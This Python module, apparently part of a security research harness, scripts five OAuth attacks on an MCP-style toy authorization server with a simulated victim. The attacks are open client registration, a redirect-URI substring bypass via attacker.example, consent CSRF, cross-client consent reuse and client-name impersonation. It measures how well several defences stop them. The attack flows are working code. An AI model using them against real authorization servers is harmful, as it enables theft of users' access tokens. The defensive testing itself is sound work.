"""Family B attack flows (scripted Arm S) and official-client flows.

The OAuth flows for B1–B5 and the legitimate Family B tasks, driven
through the toy authorization server with the scripted victim session
(attacks/victim.py). The protected-tool call goes through the MCP
client, so it is the same path the agent uses.

Stated victim policy (see attacks/victim.py): the victim approves a
consent iff the displayed name equals the name it expected to see.
For B1–B4 the victim was sent the link to connect the integration
named in it, so the expected name is the attacker client's registered
name; for B5 the victim expects the official client, which is what
the name-impersonation attack exploits.

Defence gates in these flows:
  * D1 (spec config): the authorization server itself enforces the
    spec — DCR requires a CIDMD, redirect URIs match exactly, consent
    is per-client, CSRF tokens are required, tokens are least-privilege
    with PKCE. The flows fail at the server, which is the measurement.
  * D3 (approval gate): before the victim submits a consent through
    the proper page, the stand-in approver (defences/approval.py) is
    shown the TRUE client identity and decides. B3 (CSRF) and B4/B2
    (no consent step in the vulnerable configuration) bypass the gate
    entirely — the gate never sees a consent — which is itself a
    finding: an approval gate cannot fix a missing consent step.
  * D4 (identity hardening): the authorization server disables DCR for
    unknown clients, so the attacker cannot register at all. The
    flows fail at registration.
  * D2: N/A for Family B (the harness records N/A, never runs these).
"""

from __future__ import annotations

import base64
import hashlib
import json
import secrets
from urllib.parse import parse_qs, urlparse

import requests

from attacks.victim import VictimSession
from client.mcp_client import MCPClient
from defences.approval import FamilyBApprover

OFFICIAL_CLIENT_ID = "official-mcp-client"
OFFICIAL_CLIENT_NAME = "Official MCP Client"
# The official client redirects to localhost; the attacker redirects
# to 127.0.0.1. Both reach the lab listener, but the hosts differ —
# which is what the Defence 3 stand-in checks (redirect host must
# match the registered host of the known client).
OFFICIAL_REDIRECT_URI = "http://localhost:9999/callback"
ATTACKER_REDIRECT_URI = "http://127.0.0.1:9999/callback"
ATTACKER_NAME = "Attacker App"
TRUSTED_DOMAIN = "acme.example"


def _pkce_pair() -> tuple[str, str]:
    verifier = secrets.token_urlsafe(32)
    digest = hashlib.sha256(verifier.encode("ascii")).digest()
    challenge = base64.urlsafe_b64encode(digest).rstrip(b"=").decode(
        "ascii")
    return verifier, challenge


def _code_from_location(location: str | None) -> str | None:
    if not location:
        return None
    query = parse_qs(urlparse(location).query)
    codes = query.get("code") or []
    return codes[0] if codes else None


# ----------------------------------------------------------------------
# Small OAuth helpers (all against the toy authorization server)
# ----------------------------------------------------------------------

def dcr_register(auth_base_url: str, name: str,
                 redirect_uri: str) -> tuple[bool, dict]:
    """Register a client through Dynamic Client Registration."""
    try:
        resp = requests.post(
            auth_base_url + "/oauth/register",
            json={"client_name": name, "redirect_uris": [redirect_uri]},
            timeout=10)
    except requests.RequestException as exc:
        return False, {"error": "transport", "detail": str(exc)}
    try:
        body = resp.json()
    except ValueError:
        body = {"error": "unparsable response"}
    if resp.status_code not in (200, 201):
        return False, body
    return True, body


def authorize_get(victim: VictimSession, auth_base_url: str,
                  client_id: str, redirect_uri: str,
                  scope: str, code_challenge: str | None = None):
    """GET /oauth/authorize without following the redirect.

    Returns a 3-tuple in every branch: ("code", code, redirect_uri)
    when the server issues a code immediately, ("consent", consent_json,
    None) when a consent page is shown, or ("error", body, None)
    otherwise. Callers unpack three values, so the error branches
    must not return 2-tuples."""
    params = {"response_type": "code", "client_id": client_id,
              "redirect_uri": redirect_uri, "scope": scope,
              "state": "state-" + secrets.token_hex(4)}
    if code_challenge:
        params["code_challenge"] = code_challenge
        params["code_challenge_method"] = "S256"
    resp = victim.session.get(auth_base_url + "/oauth/authorize",
                              params=params, allow_redirects=False,
                              headers={"Accept": "application/json"},
                              timeout=10)
    if resp.status_code in (301, 302, 303, 307, 308):
        code = _code_from_location(resp.headers.get("Location"))
        if code:
            return "code", code, resp.headers.get("Location")
        return "error", {"error": "redirect_without_code",
                         "location": resp.headers.get("Location")}, None
    if resp.status_code == 200:
        try:
            return "consent", resp.json(), None
        except ValueError:
            return "error", {"error": "unparsable_consent_page"}, None
    try:
        return "error", resp.json(), None
    except ValueError:
        return "error", {"error": "http_%d" % resp.status_code}, None


def submit_consent(victim: VictimSession, auth_base_url: str,
                   request_id: str, approve: bool = True,
                   csrf_token: str | None = None,
                   origin: str | None = None):
    """POST /oauth/consent. Returns a 3-tuple in every branch:
    ("code", code, location) or ("error", body, None).
    `origin` simulates a cross-site POST (B3)."""
    headers = {}
    if origin:
        headers["Origin"] = origin
    payload = {"request_id": request_id,
               "approve": "yes" if approve else "no"}
    if csrf_token:
        payload["csrf_token"] = csrf_token
    resp = victim.session.post(auth_base_url + "/oauth/consent",
                               json=payload, headers=headers,
                               allow_redirects=False, timeout=10)
    if resp.status_code in (301, 302, 303, 307, 308):
        code = _code_from_location(resp.headers.get("Location"))
        if code:
            return "code", code, resp.headers.get("Location")
        return "error", {"error": "redirect_without_code",
                         "location": resp.headers.get("Location")}, None
    try:
        return "error", resp.json(), None
    except ValueError:
        return "error", {"error": "http_%d" % resp.status_code}, None


def exchange_code(auth_base_url: str, client_id: str, code: str,
                  redirect_uri: str,
                  code_verifier: str | None = None):
    """Exchange an authorization code for tokens."""
    payload = {"grant_type": "authorization_code", "code": code,
               "client_id": client_id, "redirect_uri": redirect_uri}
    if code_verifier:
        payload["code_verifier"] = code_verifier
    try:
        resp = requests.post(auth_base_url + "/oauth/token",
                             json=payload, timeout=10)
    except requests.RequestException as exc:
        return False, {"error": "transport", "detail": str(exc)}
    try:
        body = resp.json()
    except ValueError:
        body = {"error": "unparsable response"}
    if resp.status_code != 200:
        return False, body
    return True, body


async def call_protected_tool(config, receipts, token: str):
    """Call the toy MCP server's protected tool with a bearer token.
    Returns (ok, body)."""
    client = MCPClient(receipts, timeout_s=config.tool_timeout_s)
    try:
        await client.connect_http(
            "toy-mcp", config.toy_mcp_url,
            headers={"Authorization": "Bearer %s" % token})
        result = await client.call_tool("get_account_summary", {})
    except Exception as exc:
        return False, {"error": str(exc)[:300]}
    finally:
        await client.close()
    return bool(result.get("ok")), result.get("body")


# ----------------------------------------------------------------------
# Consent with the Defence 3 gate
# ----------------------------------------------------------------------

def _consent_with_gate(config, receipts, victim: VictimSession,
                       consent: dict, expected_name: str) -> tuple:
    """Submit a consent through the Defence 3 stand-in approver when
    the cell runs under D3; otherwise the victim decides alone.

    The stand-in is shown the TRUE client identity (the registered
    name, the redirect host, the requested scopes) and approves iff
    the displayed name matches a registered known client AND the
    redirect host matches the registered host. The victim's own
    decision (name matching) is recorded alongside, so the two can be
    compared."""
    auth_base_url = config.auth_base_url
    display_name = consent.get("client_name")
    redirect_host = consent.get("redirect_host")
    victim_approves = victim.approve_consent(display_name)
    receipts.write(action="decision", status="ok", tool=None,
                   detail={"decision": "victim_consent",
                           "display_name": display_name,
                           "expected_name": expected_name,
                           "victim_approves": victim_approves})
    if config.defence != "D3":
        if not victim_approves:
            return "refused", {"reason": "victim_did_not_approve"}, None
        return submit_consent(victim, auth_base_url,
                              consent["request_id"], approve=True,
                              csrf_token=consent.get("csrf_token"))
    approver = FamilyBApprover(config.approval_policy_family_b)
    known = [{"name": OFFICIAL_CLIENT_NAME,
              "redirect_host": urlparse(OFFICIAL_REDIRECT_URI).hostname}]
    approved, reason = approver(display_name=display_name,
                                redirect_host=redirect_host,
                                scopes=consent.get("scopes") or [],
                                known_clients=known)
    receipts.write(action="approval", status="ok", tool=None,
                   detail={"approved": approved, "reason": reason,
                           "display_name": display_name,
                           "redirect_host": redirect_host})
    if not approved:
        return "refused", {"reason": reason}, None
    if not victim_approves:
        return "refused", {"reason": "victim_did_not_approve"}, None
    return submit_consent(victim, auth_base_url,
                          consent["request_id"], approve=True,
                          csrf_token=consent.get("csrf_token"))


# ----------------------------------------------------------------------
# The five attacks
# ----------------------------------------------------------------------

async def run_attack(config, receipts, spec: dict) -> dict:
    """Run one Family B attack (scripted Arm S). Returns the flow
    facts; the evaluator classifies the outcome from the audit trail
    and the authorization-server state."""
    attack_id = spec["id"]
    auth_base_url = config.auth_base_url
    victim = VictimSession(auth_base_url)
    victim.login()
    handler = {"B1": _attack_b1, "B2": _attack_b2, "B3": _attack_b3,
               "B4": _attack_b4, "B5": _attack_b5}[attack_id]
    result = await handler(config, receipts, victim)
    if isinstance(result, dict) and result.get("outcome") == "registration_failed":
        receipts.write(
            action="decision", status="error", tool=None,
            detail={"decision": "registration_failed",
                    "attack_id": attack_id,
                    "registration_error": result.get("registration_error")})
    return result


async def _finish_with_token(config, receipts, client_id: str,
                             code: str, redirect_uri: str,
                             code_verifier: str | None = None) -> dict:
    """Exchange a code and verify it by calling the protected tool."""
    ok, token_body = exchange_code(
        config.auth_base_url, client_id, code, redirect_uri,
        code_verifier=code_verifier)
    if not ok:
        return {"outcome": "token_exchange_failed",
                "token_issued": False, "tool_ok": False,
                "exchange_error": token_body}
    token = token_body.get("access_token")
    tool_ok, tool_body = await call_protected_tool(config, receipts,
                                                   token)
    receipts.write(action="decision", status="ok", tool=None,
                   detail={"decision": "token_verified_by_tool_call",
                           "tool_ok": tool_ok})
    return {"outcome": "completed", "token_issued": True,
            "tool_ok": tool_ok, "tool_body": tool_body,
            "token_scope": token_body.get("scope")}


async def _attack_b1(config, receipts, victim) -> dict:
    """B1: open DCR + attacker redirect URI."""
    victim.expected_name = ATTACKER_NAME
    ok, reg = dcr_register(config.auth_base_url, ATTACKER_NAME,
                           ATTACKER_REDIRECT_URI)
    if not ok:
        return {"outcome": "registration_failed", "token_issued": False,
                "tool_ok": False, "registration_error": reg}
    client_id = reg["client_id"]
    kind, first, _loc = authorize_get(
        victim, config.auth_base_url, client_id, ATTACKER_REDIRECT_URI,
        "account:read account:write profile")
    if kind == "code":
        return await _finish_with_token(config, receipts, client_id,
                                        first, ATTACKER_REDIRECT_URI)
    if kind != "consent":
        return {"outcome": "authorize_failed", "token_issued": False,
                "tool_ok": False, "authorize_error": first}
    kind, second, _loc = _consent_with_gate(
        config, receipts, victim, first, ATTACKER_NAME)
    if kind != "code":
        return {"outcome": "consent_failed", "token_issued": False,
                "tool_ok": False, "consent_error": second}
    return await _finish_with_token(config, receipts, client_id,
                                    second, ATTACKER_REDIRECT_URI)


async def _attack_b2(config, receipts, victim) -> dict:
    """B2: redirect-URI substring check (Salt Labs Case 1)."""
    victim.expected_name = ATTACKER_NAME
    redirect_uri = "https://attacker.example/.%s/" % TRUSTED_DOMAIN
    ok, reg = dcr_register(config.auth_base_url, ATTACKER_NAME,
                           redirect_uri)
    if not ok:
        return {"outcome": "registration_failed", "token_issued": False,
                "tool_ok": False, "registration_error": reg}
    client_id = reg["client_id"]
    kind, first, _loc = authorize_get(
        victim, config.auth_base_url, client_id, redirect_uri,
        "account:read account:write profile")
    if kind == "code":
        # No consent step: the substring check treated the client as
        # trusted. The Defence 3 gate never sees a consent here.
        receipts.write(action="decision", status="ok", tool=None,
                       detail={"decision": "no_consent_step",
                               "reason": "substring redirect check "
                               "treated the client as trusted"})
        return await _finish_with_token(config, receipts, client_id,
                                        first, redirect_uri)
    if kind != "consent":
        return {"outcome": "authorize_failed", "token_issued": False,
                "tool_ok": False, "authorize_error": first}
    kind, second, _loc = _consent_with_gate(
        config, receipts, victim, first, ATTACKER_NAME)
    if kind != "code":
        return {"outcome": "consent_failed", "token_issued": False,
                "tool_ok": False, "consent_error": second}
    return await _finish_with_token(config, receipts, client_id,
                                    second, redirect_uri)


async def _attack_b3(config, receipts, victim) -> dict:
    """B3: consent CSRF (Salt Labs Case 2)."""
    victim.expected_name = ATTACKER_NAME
    ok, reg = dcr_register(config.auth_base_url, ATTACKER_NAME,
                           ATTACKER_REDIRECT_URI)
    if not ok:
        return {"outcome": "registration_failed", "token_issued": False,
                "tool_ok": False, "registration_error": reg}
    client_id = reg["client_id"]
    kind, first, _loc = authorize_get(
        victim, config.auth_base_url, client_id, ATTACKER_REDIRECT_URI,
        "account:read account:write profile")
    if kind == "code":
        return await _finish_with_token(config, receipts, client_id,
                                        first, ATTACKER_REDIRECT_URI)
    if kind != "consent":
        return {"outcome": "authorize_failed", "token_issued": False,
                "tool_ok": False, "authorize_error": first}
    # The victim never interacts with the consent page. A crafted
    # cross-site POST submits the authorization step from the
    # attacker's website; the victim's browser attaches its session.
    # No CSRF token is sent. The Defence 3 gate is bypassed entirely:
    # it only sees consents submitted through the proper page.
    csrf_session = requests.Session()
    csrf_session.cookies.update(victim.session.cookies)
    csrf_victim = VictimSession(config.auth_base_url)
    csrf_victim.session = csrf_session
    receipts.write(action="decision", status="ok", tool=None,
                   detail={"decision": "csrf_post",
                           "reason": "consent submitted cross-site "
                           "without a CSRF token"})
    kind, second, _loc = submit_consent(
        csrf_victim, config.auth_base_url, first["request_id"],
        approve=True, csrf_token=None,
        origin="https://attacker.example")
    if kind != "code":
        return {"outcome": "consent_failed", "token_issued": False,
                "tool_ok": False, "consent_error": second}
    return await _finish_with_token(config, receipts, client_id,
                                    second, ATTACKER_REDIRECT_URI)


async def _attack_b4(config, receipts, victim) -> dict:
    """B4: cross-client consent reuse (Salt Labs Case 3)."""
    # First the victim approves the official client.
    victim.expected_name = OFFICIAL_CLIENT_NAME
    ok, token_body = await _official_flow(config, receipts, victim)
    if not ok:
        return {"outcome": "official_flow_failed",
                "token_issued": False, "tool_ok": False,
                "official_error": token_body}
    # Now the attacker client requests authorization.
    victim.expected_name = ATTACKER_NAME
    ok, reg = dcr_register(config.auth_base_url, ATTACKER_NAME,
                           ATTACKER_REDIRECT_URI)
    if not ok:
        return {"outcome": "registration_failed", "token_issued": False,
                "tool_ok": False, "registration_error": reg}
    client_id = reg["client_id"]
    kind, first, _loc = authorize_get(
        victim, config.auth_base_url, client_id, ATTACKER_REDIRECT_URI,
        "account:read account:write profile")
    if kind == "code":
        # No new consent prompt: the earlier approval of the official
        # client was reused for the attacker client. The Defence 3
        # gate never sees a consent here.
        receipts.write(action="decision", status="ok", tool=None,
                       detail={"decision": "no_consent_step",
                               "reason": "earlier approval of the "
                               "official client reused for the "
                               "attacker client"})
        return await _finish_with_token(config, receipts, client_id,
                                        first, ATTACKER_REDIRECT_URI)
    if kind != "consent":
        return {"outcome": "authorize_failed", "token_issued": False,
                "tool_ok": False, "authorize_error": first}
    kind, second, _loc = _consent_with_gate(
        config, receipts, victim, first, ATTACKER_NAME)
    if kind != "code":
        return {"outcome": "consent_failed", "token_issued": False,
                "tool_ok": False, "consent_error": second}
    return await _finish_with_token(config, receipts, client_id,
                                    second, ATTACKER_REDIRECT_URI)


async def _attack_b5(config, receipts, victim) -> dict:
    """B5: client-name impersonation via DCR metadata."""
    # The victim expects the official client — and the attacker
    # registered under exactly that name.
    victim.expected_name = OFFICIAL_CLIENT_NAME
    ok, reg = dcr_register(config.auth_base_url, OFFICIAL_CLIENT_NAME,
                           ATTACKER_REDIRECT_URI)
    if not ok:
        return {"outcome": "registration_failed", "token_issued": False,
                "tool_ok": False, "registration_error": reg}
    client_id = reg["client_id"]
    kind, first, _loc = authorize_get(
        victim, config.auth_base_url, client_id, ATTACKER_REDIRECT_URI,
        "account:read account:write profile")
    if kind == "code":
        return await _finish_with_token(config, receipts, client_id,
                                        first, ATTACKER_REDIRECT_URI)
    if kind != "consent":
        return {"outcome": "authorize_failed", "token_issued": False,
                "tool_ok": False, "authorize_error": first}
    kind, second, _loc = _consent_with_gate(
        config, receipts, victim, first, OFFICIAL_CLIENT_NAME)
    if kind != "code":
        return {"outcome": "consent_failed", "token_issued": False,
                "tool_ok": False, "consent_error": second}
    return await _finish_with_token(config, receipts, client_id,
                                    second, ATTACKER_REDIRECT_URI)


# ----------------------------------------------------------------------
# Official-client flows (legitimate Family B tasks)
# ----------------------------------------------------------------------

async def _official_flow(config, receipts, victim,
                         scope: str = "account:read"):
    """The official client's authorization-code flow with PKCE, as the
    victim. Returns (ok, token_body)."""
    verifier, challenge = _pkce_pair()
    kind, first, _loc = authorize_get(
        victim, config.auth_base_url, OFFICIAL_CLIENT_ID,
        OFFICIAL_REDIRECT_URI, scope, code_challenge=challenge)
    if kind == "code":
        code = first
    elif kind == "consent":
        kind, second, _loc = _consent_with_gate(
            config, receipts, victim, first, OFFICIAL_CLIENT_NAME)
        if kind != "code":
            return False, {"error": "consent_failed",
                           "detail": second}
        code = second
    else:
        return False, {"error": "authorize_failed", "detail": first}
    return exchange_code(config.auth_base_url, OFFICIAL_CLIENT_ID,
                         code, OFFICIAL_REDIRECT_URI,
                         code_verifier=verifier)


async def official_token(config, receipts):
    """A token for the official client (used by Arm L legit tasks)."""
    victim = VictimSession(config.auth_base_url)
    victim.login()
    victim.expected_name = OFFICIAL_CLIENT_NAME
    ok, token_body = await _official_flow(config, receipts, victim)
    if not ok:
        return None
    return token_body.get("access_token")


async def run_official_task(config, receipts, task: dict) -> dict:
    """Run one fixed legitimate Family B task (scripted)."""
    task_id = task["id"]
    victim = VictimSession(config.auth_base_url)
    victim.login()
    victim.expected_name = OFFICIAL_CLIENT_NAME
    if task_id == "L-B2":
        # Refresh an expired token, then call the tool.
        ok, token_body = await _official_flow(config, receipts, victim)
        if not ok:
            return {"outcome": "official_flow_failed",
                    "tool_ok": False, "official_error": token_body}
        refresh = token_body.get("refresh_token")
        try:
            resp = requests.post(
                config.auth_base_url + "/oauth/token",
                json={"grant_type": "refresh_token",
                      "refresh_token": refresh,
                      "client_id": OFFICIAL_CLIENT_ID}, timeout=10)
            refreshed = resp.json() if resp.status_code == 200 else {}
        except requests.RequestException as exc:
            return {"outcome": "refresh_failed", "tool_ok": False,
                    "error": str(exc)}
        token = refreshed.get("access_token")
        if not token:
            return {"outcome": "refresh_failed", "tool_ok": False,
                    "refresh_error": refreshed}
        tool_ok, tool_body = await call_protected_tool(
            config, receipts, token)
        return {"outcome": "completed", "tool_ok": tool_ok,
                "tool_body": tool_body}
    if task_id == "L-B4":
        # Disconnect (discard the token) and reconnect.
        ok, _first = await _official_flow(config, receipts, victim)
        if not ok:
            return {"outcome": "official_flow_failed",
                    "tool_ok": False, "official_error": _first}
        receipts.write(action="decision", status="ok", tool=None,
                       detail={"decision": "disconnect",
                               "reason": "official client disconnected; "
                               "reconnecting"})
        ok, token_body = await _official_flow(config, receipts, victim)
        if not ok:
            return {"outcome": "reconnect_failed", "tool_ok": False,
                    "official_error": token_body}
        tool_ok, tool_body = await call_protected_tool(
            config, receipts, token_body.get("access_token"))
        return {"outcome": "completed", "tool_ok": tool_ok,
                "tool_body": tool_body}
    # L-B1, L-B3, L-B5: official flow (L-B5 with least-privilege scope
    # only), then call the protected tool.
    scope = "account:read" if task_id == "L-B5" else "account:read"
    ok, token_body = await _official_flow(config, receipts, victim,
                                          scope=scope)
    if not ok:
        return {"outcome": "official_flow_failed", "tool_ok": False,
                "official_error": token_body}
    tool_ok, tool_body = await call_protected_tool(
        config, receipts, token_body.get("access_token"))
    return {"outcome": "completed", "tool_ok": tool_ok,
            "tool_body": tool_body}
